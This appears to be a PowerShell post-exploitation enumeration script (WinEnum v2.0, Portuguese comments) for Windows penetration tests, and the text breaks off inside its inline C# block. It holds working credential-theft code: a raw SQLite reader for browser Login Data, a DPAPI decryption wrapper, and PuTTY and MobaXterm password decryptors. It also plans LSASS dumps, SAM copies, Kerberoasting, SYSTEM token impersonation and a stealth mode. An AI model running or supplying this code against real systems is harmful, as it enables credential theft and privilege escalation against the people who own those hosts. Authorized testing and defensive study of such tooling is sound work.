#requires -Version 5.1
# ============================================================
#  WinEnum.ps1 - Enumeracao Completa para Windows (FULL) v2.0
#  100% NATIVO (sem internet, sem ferramentas externas)
#
#  Secoes:
#    [0]  HOSTNAME / WHOAMI
#    [1]  Propriedades do Sistema e do SO
#    [2]  Usuarios, Grupos, Privilegios
#    [3]  Interfaces de Rede
#    [4]  Processos e Servicos
#    [5]  Tarefas e Programas
#    [6]  Credenciais Nativas
#    [7]  Privesc
#    [8]  Caca a Senhas em Arquivos
#    [9]  AD (LDAP nativo + AD CS)
#    [10] Privesc Adicional (COM hijack, WMI persistence, DLL hijack, named pipes)
#    [11] Credenciais Adicionais (Chrome v80+ AES-GCM, Kerberos tickets, clipboard)
#    [12] Deteccao (AV/EDR, AMSI/ETW, AppLocker/WDAC, Credential Guard, VM fingerprint)
#    [13] SCCM / MECM
#    [14] Estrutura de Diretorios (Arvore)
#    [15] PRINT SPOOLER (disponibilidade + superficie de ataque)
#
#  Uso:
#    powershell -ep bypass -f WinEnum.ps1
#    powershell -ep bypass -f WinEnum.ps1 -OutputDir D:\Out -Sections Creds,Privesc -Quick
#    powershell -ep bypass -f WinEnum.ps1 -Format html -LiveOutput
#
#  Saida: <OutputDir>\enum_resultado.{txt,json,csv,html} + <OutputDir>\enum_dumps\
#
#  Integridade: antes de executar em um host do engajamento, confirme o
#  hash deste arquivo com quem o distribuiu:
#    Get-FileHash .\WinEnum.ps1 -Algorithm SHA256
#  Um hash divergente do combinado indica possivel adulteracao do script.
# ============================================================

<#
.SYNOPSIS
    WinEnum v2.0 -- Windows Post-Exploitation Enumeration Toolkit

.DESCRIPTION
    Script PowerShell standalone para enumeracao completa de ambientes Windows
    durante testes de penetracao autorizados. Sem dependencias externas -- usa
    APIs nativas, WMI, ADSI e C# inline (P/Invoke).

    Cobre 50+ tecnicas em 15 secoes: system info, network, users, services,
    credentials, privilege escalation, Active Directory (Kerberoasting, AS-REP,
    AD CS ESC1-ESC8, Shadow Credentials), SCCM/MECM, AV/EDR detection,
    PrintNightmare assessment, e mais.

    Gera relatorios em TXT, JSON, CSV e HTML com risk scoring automatico.

.PARAMETER OutputDir
    Diretorio de saida para relatorios e dumps. Default: C:\Temp

.PARAMETER Sections
    Lista de secoes a executar. Valores validos:
    Host, System, Users, Network, Procs, Tasks, Creds, Privesc, Files,
    AD, PrivescAdv, CredsAdv, Detection, SCCM, Tree, Spooler,
    AdvRecon, ADAbuse, Forensics, Infra
    Se omitido, executa todas as secoes.

.PARAMETER Quick
    Modo rapido -- pula enumeracoes demoradas (arvore de diretorios, busca em arquivos).

.PARAMETER NoDump
    Nao copia artefatos (SAM, Login Data, etc.), apenas enumera.

.PARAMETER LiveOutput
    Mostra findings no console em tempo real conforme sao descobertos.

.PARAMETER Format
    Formato de saida: txt, json, csv, html, all. Default: all

.PARAMETER TimeoutSec
    Timeout maximo por secao em segundos. Default: 120

.PARAMETER Redact
    Redacta credenciais (passwords, tokens, API keys) no output.

.PARAMETER AutoCleanMin
    Auto-deleta artefatos apos N minutos. 0 = desabilitado. Default: 0

.PARAMETER Stealth
    Modo stealth: suprime output no console, sem banner, sem cores. Apenas gera arquivos.

.PARAMETER NoColor
    Desabilita cores no output do console (util para redirecionamento).

.EXAMPLE
    .\WinEnum.ps1
    Executa enumeracao completa com todas as secoes.

.EXAMPLE
    .\WinEnum.ps1 -Sections Privesc,Creds -Quick
    Apenas privilege escalation e credenciais, modo rapido.

.EXAMPLE
    .\WinEnum.ps1 -Format html -Redact -LiveOutput
    HTML com credenciais redactadas e output em tempo real.

.EXAMPLE
    .\WinEnum.ps1 -NoDump -AutoCleanMin 30
    Sem dumps de memoria, auto-limpeza em 30 minutos.

.EXAMPLE
    .\WinEnum.ps1 -Sections AD -OutputDir D:\Pentest\Out
    Apenas enumeracao Active Directory, saida em diretorio customizado.

.NOTES
    Requer PowerShell 5.1+ (Windows 10/11/Server 2016+).
    Elevacao (Admin) recomendada para enumeracao completa.
    Exit code = risk score (0=limpo, >0=risco encontrado).
    EXCLUSIVAMENTE para testes de penetracao autorizados.

.LINK
    https://github.com/vinniboy021-blip/WinEnum
#>
[CmdletBinding()]
param(
    [string]$OutputDir = "C:\Temp",
    [string[]]$Sections = @(),
    [switch]$Quick,
    [switch]$NoDump,
    [switch]$LiveOutput,
    [ValidateSet("txt","json","csv","html","all")]
    [string]$Format = "all",
    [int]$TimeoutSec = 120,
    [switch]$Redact,
    [int]$AutoCleanMin = 0,
    [switch]$Stealth,
    [switch]$NoColor
)

# --- Stealth mode: suppress console output, reduce disk writes ---
if ($Stealth) { $NoColor = $true }

# Helper: Write-Host wrapper that respects NoColor and Stealth
function Write-C([string]$Text, [string]$Color = 'Gray') {
    if ($Stealth) { return }
    if ($NoColor) { Write-Host $Text } else { Write-Host $Text -ForegroundColor $Color }
}

# --- Banner ---
if (-not $Stealth) {
$banner = @"

 +==============================================================+
 |          __        ___       _____                            |
 |          \ \      / (_)_ __ | ____|_ __  _   _ _ __ ___      |
 |           \ \ /\ / /| | '_ \|  _| | '_ \| | | | '_ ' _ \   |
 |            \ V  V / | | | | | |___| | | | |_| | | | | | |   |
 |             \_/\_/  |_|_| |_|_____|_| |_|\__,_|_| |_| |_|   |
 |                                                              |
 |          Windows Post-Exploitation Enumeration v2.0          |
 |          github.com/vinniboy021-blip/WinEnum                 |
 +==============================================================+
"@
Write-C $banner 'Cyan'
Write-C " [*] Timestamp : $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" 'DarkGray'
Write-C " [*] User      : $env:USERDOMAIN\$env:USERNAME" 'DarkGray'
Write-C " [*] Host      : $env:COMPUTERNAME" 'DarkGray'
Write-C " [*] Elevated  : $([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)" 'DarkGray'
Write-C " [*] PS Version: $($PSVersionTable.PSVersion)" 'DarkGray'
Write-C " [*] Sections  : $(if ($Sections.Count -eq 0) { 'ALL' } else { $Sections -join ', ' })" 'DarkGray'
Write-C " [*] Format    : $Format | Quick=$Quick | NoDump=$NoDump | Redact=$Redact | Stealth=$Stealth" 'DarkGray'
Write-C ""
}

# --- Mapa de secoes para filtragem por -Sections ---
$SectionMap = @{
    'Host'='HOSTNAME','WHOAMI'
    'System'='PROPRIEDADES DO SISTEMA E DO SO','PATCHES / HOTFIXES'
    'Users'='USUARIOS LOCAIS','GRUPOS LOCAIS','PRIVILEGIOS E GRUPOS DO USUARIO ATUAL'
    'Network'='INTERFACES DE REDE','CONEXOES ATIVAS (netstat)','SESSOES RDP','DRIVES DE REDE'
    'Procs'='PROCESSOS','SERVICOS','SERVICOS COM PATH SEM ASPAS (Privesc)','SERVICOS POSSIVELMENTE MODIFICAVEIS (binario gravavel)'
    'Tasks'='TAREFAS AGENDADAS','PROGRAMAS INSTALADOS'
    'Creds'='CREDS SALVAS (cmdkey)','WINDOWS CREDENTIAL VAULT (vaultcmd)','REGISTRO - AUTLOGON','REGISTRO - AUTLOGON ALTERNATIVO (Alt*)','REGISTRO - VNC / WinSCP / PuTTY','DPAPI MASTER KEYS','LSA SECRETS / CACHED DOMAIN CREDS (requer SYSTEM)'
    'Privesc'='DIRETORIOS ESCRIVEIS NO PATH (Hijack)','ALWAYS INSTALL ELEVATED (MSI)','UAC CONFIG','LAPS'
    'Files'='BUSCA POR STRINGS SENSIVEIS','HISTORICO POWERSHELL','SENHAS WIFI','GPP CPASSWORD (MS14-025)','VAULTS / CONFIGS SENSIVEIS'
    'AD'='INFO DE DOMINIO','GRUPOS DE ALTO VALOR','COMPARTIMENTOS (SMB)','DCs DO DOMINIO','SPNs REGISTRADOS (Kerberoast)','AS-REP ROASTABLE','DELEGACAO','GPOs APLICADAS','AD CS (CERTIFICATE SERVICES)'
    'PrivescAdv'='SDDL DE SERVICOS','TAREFAS AGENDADAS COM ACTION GRAVAVEL','REGISTRO - RUN / RUNONCE','EXCLUSOES DO DEFENDER','WSUS VIA HTTP','PSModulePath GRAVAVEL','SHARES SMB GRAVAVEIS','IFEO (Debugger)','LSA PROTECTION (RunAsPPL)','COM HIJACKING','WMI PERSISTENCE','NAMED PIPES','DLL SEARCH ORDER HIJACK'
    'CredsAdv'='BACKUP SAM/SYSTEM (copia)','CHAVES SSH','CLOUD CREDS','GIT CREDENTIALS / .netrc','BROWSER CREDENTIALS (SQLite nativo + DPAPI)','SNMP COMMUNITY STRINGS','OUTLOOK / IMAP','VARIAVEIS DE AMBIENTE COM SEGREDOS','SENHAS EM REGISTRO (connection strings)','FILEZILLA / WINSCCP / MOBAXTERM / HEIDISQL','LOGS DE INSTALACAO COM SENHAS','KERBEROS TICKETS','CLIPBOARD','LSASS MINIDUMP','TOKENS DE OUTROS USUARIOS'
    'Detection'='POLITICA DE AUDITORIA','LOGGING POWERSHELL','DUMPS DE CRASH','BITLOCKER','PS LANGUAGE MODE','AV / EDR DETECTION','AMSI / ETW STATUS','APPLOCKER / WDAC','CREDENTIAL GUARD / VBS','VM / SANDBOX FINGERPRINT'
    'SCCM'='SCCM / MECM'
    'Tree'='ESTRUTURA DE DIRETORIOS (ARVORE)'
    'Spooler'='PRINT SPOOLER'
    'AdvRecon'='DPAPI CREDENTIAL BLOBS','DPAPI PROTECT STORAGE','WINDOWS VAULT DETALHADO','RDP SAVED CONNECTIONS','WINRM / PSREMOTING','RBCD ABUSE CANDIDATES','LAPS V2 (WINDOWS LAPS)','GMSA ACCOUNTS','ADMINSDHOLDER','DNS ADMIN ABUSE','BACKUP OPERATORS ABUSE','CACHED GPP LOCAL','UNATTEND / SYSPREP FILES','IIS APPLICATION POOLS','DOCKER / CONTAINER','WSL DETECTION','PROXY / WPAD','LLMNR / NBT-NS / MDNS','IPV6 RELAY SURFACE','NTLM SETTINGS','COERCE ATTACK SURFACE','MACHINE ACCOUNT QUOTA','PASSWORD POLICY','FINE-GRAINED PASSWORD POLICIES','AD TRUST RELATIONSHIPS'
    'ADAbuse'='AD ACL ABUSE PATHS','DCSYNC RIGHTS','SID HISTORY','PRE-CREATED COMPUTER ACCOUNTS','STALE ACCOUNTS'
    'Forensics'='FAILED LOGON EVENTS','SCRIPTBLOCK LOG MINING','SYSMON DETECTION','ETW THREAT INTEL','RECENT FILES','ACTIVE SESSIONS'
    'Infra'='MSSQL INSTANCES','MSSQL LINKED SERVERS','CERTIFICATES WITH PRIVATE KEY','CLM BYPASS INDICATORS','CREDENTIAL FILE SWEEP','AV EXCLUSION PATHS (BROAD)','WRITABLE COM DLLS','NET-NTLMv1 DOWNGRADE VECTORS'
}

# Helper: verifica se uma secao deve rodar com base em -Sections
function Should-RunSection([string]$Name) {
    if ($Sections.Count -eq 0) { return $true }
    foreach ($s in $Sections) {
        if ($SectionMap.ContainsKey($s) -and $SectionMap[$s] -contains $Name) { return $true }
        if ($Name -match [regex]::Escape($s)) { return $true }
    }
    return $false
}

# --- Caminhos de saida: relatorio texto, JSON estruturado, CSV para importacao e diretorio de dumps ---
$Out     = Join-Path $OutputDir "enum_resultado.txt"      # Relatorio principal em texto puro
$OutJson = Join-Path $OutputDir "enum_resultado.json"      # Achados estruturados em JSON (para parsing automatizado)
$OutCsv  = Join-Path $OutputDir "enum_resultado.csv"       # Achados em CSV (para importacao em planilhas/SIEM)
$OutHtml = Join-Path $OutputDir "enum_resultado.html"      # Relatorio HTML com tabela colorida por severidade
$DumpDir = Join-Path $OutputDir "enum_dumps"               # Diretorio para artefatos copiados (SAM, Login Data, etc.)

# Valida -Sections: rejeita valores invalidos
if ($Sections.Count -gt 0) {
    $validSections = $SectionMap.Keys
    foreach ($s in $Sections) {
        if ($s -notin $validSections) {
            Write-Warning "Secao invalida: '$s'. Validas: $($validSections -join ', ')"
        }
    }
}

# Cria diretorios de saida caso nao existam (primeira execucao no host)
if (!(Test-Path $OutputDir)) { New-Item -ItemType Directory -Path $OutputDir -Force | Out-Null }
if (!(Test-Path $DumpDir))   { New-Item -ItemType Directory -Path $DumpDir -Force | Out-Null }

# Restringe ACL do diretorio de saida: apenas o usuario atual tem acesso (owner-only)
try {
    $acl = Get-Acl $OutputDir -ErrorAction SilentlyContinue
    if ($acl) {
        $acl.SetAccessRuleProtection($true, $false)
        $rule = New-Object System.Security.AccessControl.FileSystemAccessRule(
            [System.Security.Principal.WindowsIdentity]::GetCurrent().Name,
            "FullControl", "ContainerInherit,ObjectInherit", "None", "Allow")
        $acl.AddAccessRule($rule)
        Set-Acl $OutputDir $acl -ErrorAction SilentlyContinue
    }
} catch { }

# Contadores de progresso
$script:SectionsDone = 0
$script:SectionsTotal = 0
# Conta total de secoes que serao executadas
foreach ($key in $SectionMap.Keys) {
    if ($Sections.Count -eq 0 -or $key -in $Sections) {
        $script:SectionsTotal += $SectionMap[$key].Count
    }
}

# ============================================================
# C# INLINE (Add-Type; zero dependencias externas)
# ============================================================
# Bloco de codigo C# compilado em memoria via Add-Type.
# Fornece funcionalidades que nao existem nativamente em PowerShell:
#   - SqliteReader: parser SQLite puro (sem DLL externa) para ler Login Data de browsers
#   - Dpapi: wrapper P/Invoke de CryptUnprotectData para decriptar blobs DPAPI
#   - PuTTY: decriptador de senhas salvas no registro do PuTTY (AES-CBC com chave derivada de host+user)
#   - MobaXterm: decriptador de senhas do MobaXterm (AES-CBC com master password padrao)
#   - Privileges: manipulacao de tokens Windows para habilitar SeDebugPrivilege e impersonar SYSTEM
$NativeCs = @'
using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;

namespace WinEnumNative
{
    // Leitor SQLite minimo: parseia o formato de arquivo SQLite3 diretamente em bytes,
    // sem depender de System.Data.SQLite ou qualquer DLL nativa.
    // Usado para extrair credenciais dos bancos Login Data do Chrome/Edge/Brave.
    public class SqliteReader : IDisposable
    {
        private byte[] _data;       // Conteudo completo do arquivo SQLite carregado em memoria
        private int _pageSize;      // Tamanho de cada pagina B-tree (lido do header, offset 16)
        private int _pageCount;     // Total de paginas no arquivo
        private Dictionary<string, TableInfo> _tables = new Dictionary<string, TableInfo>(StringComparer.OrdinalIgnoreCase);

        // Metadados de cada tabela: nome, pagina raiz na B-tree, colunas e SQL de criacao
        public class TableInfo { public string Name; public int RootPage; public List<string> Columns = new List<string>(); public string Sql; }
        // Linha generica: dicionario coluna->valor, com indexador por nome de coluna
        public class Row { public Dictionary<string, object> Values = new Dictionary<string, object>(StringComparer.OrdinalIgnoreCase); public object this[string col] { get { return Values.ContainsKey(col) ? Values[col] : null; } } }

        // Construtor: carrega o arquivo inteiro em _data, valida o magic header SQLite e parseia o schema
        public SqliteReader(string path)
        {
            _data = File.ReadAllBytes(path);
            if (_data.Length < 100) throw new Exception("SQLite: arquivo muito pequeno");
            if (Encoding.ASCII.GetString(_data, 0, 16) != "SQLite format 3\0") throw new Exception("SQLite: header invalido");
            int rawPageSize = (int)ReadUInt16BE(16);    // Offset 16-17 do header: tamanho da pagina (1 = 65536)
            _pageSize = rawPageSize == 1 ? 65536 : rawPageSize;
            _pageCount = _data.Length / _pageSize;
            ParseSchema();  // Le a tabela sqlite_master (pagina 1) para mapear todas as tabelas
        }
        public void Dispose() { _data = null; }  // Libera o buffer em memoria
        // Leitores big-endian com bounds checking: SQLite armazena inteiros em network byte order
        private ushort ReadUInt16BE(int off) { if (!InBounds(off, 2)) return 0; return (ushort)((_data[off] << 8) | _data[off + 1]); }
        private uint ReadUInt32BE(int off) { if (!InBounds(off, 4)) return 0; return (uint)((_data[off] << 24) | (_data[off + 1] << 16) | (_data[off + 2] << 8) | _data[off + 3]); }
        // Le um varint SQLite (1-9 bytes, MSB indica continuacao) -- com bounds check
        private long ReadVarInt(int off, out int bytesRead)
        {
            long v = 0; bytesRead = 0;
            for (int i = 0; i < 9; i++)
            {
                if (!InBounds(off + i, 1)) break;
                byte b = _data[off + i]; bytesRead++;
                if (i == 8) { v = (v << 8) | b; break; }
                v = (v << 7) | (long)(b & 0x7F);
                if ((b & 0x80) == 0) break;
            }
            return v;
        }
        // Parseia a tabela sqlite_master (pagina 1) para descobrir todas as tabelas do banco,
        // suas colunas e paginas raiz na B-tree. Isso permite ReadTable("logins") depois.
        private void ParseSchema()
        {
            var rows = ReadTableFromPage(1, null);  // Pagina 1 sempre contem sqlite_master
            foreach (var r in rows)
            {
                var type = r["type"] as string; if (type != "table") continue;
                var name = r["name"] as string; var sql = r["sql"] as string; var root = r["rootpage"];
                if (name == null || sql == null) continue;
                var ti = new TableInfo { Name = name, RootPage = Convert.ToInt32(root), Sql = sql };
                int p1 = sql.IndexOf('('); int p2 = sql.LastIndexOf(')');
                if (p1 > 0 && p2 > p1)
                {
                    var cols = sql.Substring(p1 + 1, p2 - p1 - 1);
                    foreach (var part in SplitTopLevel(cols))
                    {
                        var trimmed = part.Trim();
                        if (trimmed.StartsWith("PRIMARY") || trimmed.StartsWith("UNIQUE") || trimmed.StartsWith("CHECK") || trimmed.StartsWith("FOREIGN") || trimmed.StartsWith("CONSTRAINT")) continue;
                        int sp = trimmed.IndexOf(' '); int sp2 = trimmed.IndexOf('(');
                        int cut = sp; if (sp2 > 0 && (sp < 0 || sp2 < sp)) cut = sp2;
                        var colName = cut > 0 ? trimmed.Substring(0, cut).Trim().Trim('"', '[', ']') : trimmed.Trim('"', '[', ']');
                        if (!string.IsNullOrEmpty(colName)) ti.Columns.Add(colName);
                    }
                }
                _tables[name] = ti;
            }
        }
        // Divide uma string por virgulas, mas apenas no nivel superior (ignora virgulas dentro de parenteses)
        // Usado para separar definicoes de colunas no SQL de CREATE TABLE
        private static List<string> SplitTopLevel(string s)
        {
            var result = new List<string>(); int depth = 0; int start = 0;
            for (int i = 0; i < s.Length; i++)
            {
                char c = s[i];
                if (c == '(') depth++; else if (c == ')') depth--;
                else if (c == ',' && depth == 0) { result.Add(s.Substring(start, i - start)); start = i + 1; }
            }
            result.Add(s.Substring(start)); return result;
        }
        // API publica: le todas as linhas de uma tabela pelo nome (ex: "logins")
        public List<Row> ReadTable(string tableName)
        {
            if (!_tables.ContainsKey(tableName)) return new List<Row>();
            return ReadTableFromPage(_tables[tableName].RootPage, _tables[tableName]);
        }
        // Arquivos SQLite truncados/corrompidos (ex: copiados com o browser ainda escrevendo) podem
        // conter offsets que apontam fora do buffer. Esta checagem evita IndexOutOfRangeException
        // e permite que a leitura prossiga com as linhas que ainda forem validas.
        private bool InBounds(int off, int len) { return off >= 0 && len >= 0 && off + len <= _data.Length; }

        // Percorre recursivamente a B-tree do SQLite a partir de uma pagina.
        // pageType 0x0D = leaf table (contem dados), 0x05 = interior table (contem ponteiros para filhos).
        private List<Row> ReadTableFromPage(int pageNum, TableInfo ti)
        {
            var result = new List<Row>();
            if (pageNum < 1 || pageNum > _pageCount) return result;
            int pageStart = (pageNum - 1) * _pageSize;
            if (!InBounds(pageStart, _pageSize)) return result;
            byte pageType = _data[pageStart];
            try
            {
                if (pageType == 0x0D)  // Pagina folha: contem os registros reais
                {
                    int cellCount = ReadUInt16BE(pageStart + 3); int cellPtrStart = pageStart + 8;
                    for (int i = 0; i < cellCount; i++)
                    {
                        if (!InBounds(cellPtrStart + i * 2, 2)) break;
                        int cellOff = (int)ReadUInt16BE(cellPtrStart + i * 2); int cellAbs = pageStart + cellOff;
                        if (!InBounds(cellAbs, 1)) continue;
                        int br; long pl = ReadVarInt(cellAbs, out br); int br2; ReadVarInt(cellAbs + br, out br2);
                        if (pl < 0 || !InBounds(cellAbs + br + br2, (int)Math.Min(pl, int.MaxValue - cellAbs - br - br2))) continue;
                        var row = ParseRecord(cellAbs + br + br2, (int)pl, ti); if (row != null) result.Add(row);
                    }
                }
                else if (pageType == 0x05)  // Pagina interior: contem ponteiros para paginas filhas
                {
                    int cellCount = ReadUInt16BE(pageStart + 3); int cellPtrStart = pageStart + 12;
                    if (!InBounds(pageStart + 8, 4)) return result;
                    int rightChild = (int)ReadUInt32BE(pageStart + 8);
                    for (int i = 0; i < cellCount; i++)
                    {
                        if (!InBounds(cellPtrStart + i * 2, 2)) break;
                        int cellOff = (int)ReadUInt16BE(cellPtrStart + i * 2); int cellAbs = pageStart + cellOff;
                        if (!InBounds(cellAbs, 4)) continue;
                        int leftChild = (int)ReadUInt32BE(cellAbs); result.AddRange(ReadTableFromPage(leftChild, ti));
                    }
                    result.AddRange(ReadTableFromPage(rightChild, ti));
                }
            }
            catch (IndexOutOfRangeException) { /* pagina corrompida: devolve o que ja foi lido */ }
            return result;
        }
        // Desserializa um registro SQLite: le o header de tipos serializados e depois os valores.
        // Retorna null se o registro estiver corrompido (bounds check falha).
        private Row ParseRecord(int payloadStart, int payloadLen, TableInfo ti)
        {
            try
            {
            int tmpBr; long hdrLenL = ReadVarInt(payloadStart, out tmpBr); int hdrLen = (int)hdrLenL;
            int hdrEnd = payloadStart + hdrLen; var types = new List<long>(); int pos = payloadStart + tmpBr;
            if (hdrLen < 0 || !InBounds(payloadStart, hdrLen)) return null;
            while (pos < hdrEnd) { long st = ReadVarInt(pos, out tmpBr); types.Add(st); pos += tmpBr; }
            var row = new Row(); int dataPos = hdrEnd; int colIdx = 0;
            foreach (var t in types)
            {
                string colName = (ti != null && colIdx < ti.Columns.Count) ? ti.Columns[colIdx] : ("col" + colIdx);
                if (!InBounds(dataPos, 0)) break;
                object val = ReadValue(t, dataPos, out dataPos); row.Values[colName] = val; colIdx++;
            }
            return row;
            }
            catch (IndexOutOfRangeException) { return null; }
        }
        // Decodifica um valor SQLite pelo seu serial type (tipo 0=NULL, 1-6=inteiros, 7=float,
        // 8-9=constantes 0/1, >=12 par=blob, >=13 impar=texto UTF-8)
        private object ReadValue(long serialType, int dataPos, out int newPos)
        {
            if (serialType == 0) { newPos = dataPos; return null; }
            if (serialType == 1) { if (!InBounds(dataPos, 1)) { newPos = dataPos; return null; } newPos = dataPos + 1; return (long)(sbyte)_data[dataPos]; }
            if (serialType == 2) { if (!InBounds(dataPos, 2)) { newPos = dataPos; return null; } newPos = dataPos + 2; return (long)ReadInt16BE(dataPos); }
            if (serialType == 3) { if (!InBounds(dataPos, 3)) { newPos = dataPos; return null; } newPos = dataPos + 3; return (long)ReadInt24BE(dataPos); }
            if (serialType == 4) { if (!InBounds(dataPos, 4)) { newPos = dataPos; return null; } newPos = dataPos + 4; return (long)ReadInt32BE(dataPos); }
            if (serialType == 5) { if (!InBounds(dataPos, 6)) { newPos = dataPos; return null; } newPos = dataPos + 6; return ReadInt48BE(dataPos); }
            if (serialType == 6) { if (!InBounds(dataPos, 8)) { newPos = dataPos; return null; } newPos = dataPos + 8; return ReadInt64BE(dataPos); }
            if (serialType == 7) { if (!InBounds(dataPos, 8)) { newPos = dataPos; return null; } newPos = dataPos + 8; return BitConverter.ToDouble(ReverseBytes(_data, dataPos, 8), 0); }
            if (serialType == 8) { newPos = dataPos; return 0L; }
            if (serialType == 9) { newPos = dataPos; return 1L; }
            if (serialType >= 12 && (serialType % 2) == 0) { int len = (int)((serialType - 12) / 2); if (len < 0 || !InBounds(dataPos, len)) { newPos = dataPos; return null; } var b = new byte[len]; Buffer.BlockCopy(_data, dataPos, b, 0, len); newPos = dataPos + len; return b; }
            if (serialType >= 13 && (serialType % 2) == 1) { int len = (int)((serialType - 13) / 2); if (len < 0 || !InBounds(dataPos, len)) { newPos = dataPos; return null; } var s = Encoding.UTF8.GetString(_data, dataPos, len); newPos = dataPos + len; return s; }
            newPos = dataPos; return null;
        }
        private short ReadInt16BE(int off) { if (!InBounds(off, 2)) return 0; return (short)((_data[off] << 8) | _data[off + 1]); }
        private int ReadInt24BE(int off) { if (!InBounds(off, 3)) return 0; return (_data[off] << 16) | (_data[off + 1] << 8) | _data[off + 2]; }
        private int ReadInt32BE(int off) { if (!InBounds(off, 4)) return 0; return (_data[off] << 24) | (_data[off + 1] << 16) | (_data[off + 2] << 8) | _data[off + 3]; }
        private long ReadInt48BE(int off) { if (!InBounds(off, 6)) return 0; long v = 0; for (int i = 0; i < 6; i++) v = (v << 8) | _data[off + i]; if ((v & 0x800000000000L) != 0) v |= unchecked((long)0xFFFF000000000000L); return v; }
        private long ReadInt64BE(int off) { if (!InBounds(off, 8)) return 0; long v = 0; for (int i = 0; i < 8; i++) v = (v << 8) | _data[off + i]; return v; }
        private byte[] ReverseBytes(byte[] src, int off, int len) { var b = new byte[len]; for (int i = 0; i < len; i++) b[i] = src[off + len - 1 - i]; return b; }
    }

    // Wrapper para CryptUnprotectData (DPAPI do Windows).
    // Decripta blobs protegidos pelo usuario logado (ex: senhas de browser Chromium).
    // Funciona apenas no contexto do mesmo usuario que encriptou o dado.
    public static class Dpapi
    {
        [StructLayout(LayoutKind.Sequential)] struct DATA_BLOB { public int cbData; public IntPtr pbData; }
        [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Auto)]
        static extern bool CryptUnprotectData(ref DATA_BLOB pDataIn, StringBuilder ppszDataDescr, ref DATA_BLOB pOptionalEntropy, IntPtr pvReserved, IntPtr pPromptStruct, int dwFlags, ref DATA_BLOB pDataOut);
        [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr hMem);
        public static byte[] Unprotect(byte[] data, byte[] entropy = null)
        {
            DATA_BLOB inBlob = new DATA_BLOB { cbData = data.Length, pbData = Marshal.AllocHGlobal(data.Length) };
            Marshal.Copy(data, 0, inBlob.pbData, data.Length);
            DATA_BLOB outBlob = new DATA_BLOB(); DATA_BLOB entBlob = new DATA_BLOB(); IntPtr entPtr = IntPtr.Zero;
            try
            {
                if (entropy != null && entropy.Length > 0) { entPtr = Marshal.AllocHGlobal(entropy.Length); Marshal.Copy(entropy, 0, entPtr, entropy.Length); entBlob.cbData = entropy.Length; entBlob.pbData = entPtr; }
                if (!CryptUnprotectData(ref inBlob, null, ref entBlob, IntPtr.Zero, IntPtr.Zero, 0, ref outBlob)) throw new Exception("CryptUnprotectData falhou: " + Marshal.GetLastWin32Error());
                byte[] result = new byte[outBlob.cbData]; Marshal.Copy(outBlob.pbData, result, 0, outBlob.cbData); return result;
            }
            finally { Marshal.FreeHGlobal(inBlob.pbData); if (outBlob.pbData != IntPtr.Zero) LocalFree(outBlob.pbData); if (entPtr != IntPtr.Zero) Marshal.FreeHGlobal(entPtr); }
        }
    }

    // Decriptador de senhas salvas em sessoes PuTTY no registro do Windows.
    // A chave AES-128 e derivada de SHA1(host + username), truncada em 16 bytes.
    // IV zerado, CBC, sem padding -- formato proprietario do PuTTY.
    public static class PuTTY
    {
        // Recebe host, username e o hexadecimal da senha cifrada (do registro)
        public static string Decrypt(string host, string username, string hexCipher)
        {
            if (string.IsNullOrEmpty(hexCipher)) return null;
            try
            {
                var cipher = HexToBytes(hexCipher);
                var key = SHA1.Create().ComputeHash(Encoding.UTF8.GetBytes(host + username));
                var aesKey = new byte[16]; Array.Copy(key, 0, aesKey, 0, 16);
                var iv = new byte[16]; var aes = Aes.Create();
                aes.Key = aesKey; aes.IV = iv; aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.None;
                using (var ms = new MemoryStream(cipher)) using (var cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Read))
                { var buf = new byte[cipher.Length]; int n = cs.Read(buf, 0, buf.Length); return Encoding.UTF8.GetString(buf, 0, n).TrimEnd('\0'); }
            }
            catch { return null; }
        }
        private static byte[] HexToBytes(string hex) { hex = hex.Replace(" ", "").Replace("-", ""); var b = new byte[hex.Length / 2]; for (int i = 0; i < b.Length; i++) b[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16); return b; }
    }

    // Decriptador de senhas do MobaXterm.
    // Usa AES-CBC com chave derivada de MD5 da master password (padrao: "MobaXterm").
    // Os primeiros 16 bytes do base64 sao o IV; o restante e o ciphertext.
    public static class MobaXterm
    {
        // base64: senha cifrada do MobaXterm.ini; masterPassword: padrao "MobaXterm" se nao customizada
        public static string Decrypt(string base64, string masterPassword = "MobaXterm")
        {
            if (string.IsNullOrEmpty(base64)) return null;
            try
            {
                var cipher = Convert.FromBase64String(base64);
                var key = MD5.Create().ComputeHash(Encoding.UTF8.GetBytes(masterPassword));
                var aes = Aes.Create(); aes.Key = key; aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.PKCS7;
                if (cipher.Length < 32) return null;
                var iv = new byte[16]; Buffer.BlockCopy(cipher, 0, iv, 0, 16);
                var data = new byte[cipher.Length - 16]; Buffer.BlockCopy(cipher, 16, data, 0, data.Length); aes.IV = iv;
                using (var ms = new MemoryStream(data)) using (var cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Read))
                { var buf = new byte[data.Length]; int n = cs.Read(buf, 0, buf.Length); return Encoding.UTF8.GetString(buf, 0, n); }
            }
            catch { return null; }
        }
    }

    // Manipulacao de privilegios e tokens Windows via P/Invoke.
    // Permite habilitar SeDebugPrivilege e impersonar NT AUTHORITY\SYSTEM
    // duplicando o token de processos privilegiados (winlogon, lsass, services).
    public static class Privileges
    {
        // P/Invoke declarations para APIs de token e processo do Windows
        [DllImport("advapi32.dll", SetLastError = true)] static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);
        [DllImport("advapi32.dll", SetLastError = true)] static extern bool LookupPrivilegeValue(string lpSystemName, string lpName, out long lpLuid);
        [DllImport("advapi32.dll", SetLastError = true)] static extern bool AdjustTokenPrivileges(IntPtr TokenHandle, bool DisableAllPrivileges, ref TOKEN_PRIVILEGES NewState, int BufferLength, IntPtr PreviousState, IntPtr ReturnLength);
        [DllImport("advapi32.dll", SetLastError = true)] static extern bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess, IntPtr lpTokenAttributes, int ImpersonationLevel, int TokenType, out IntPtr phNewToken);
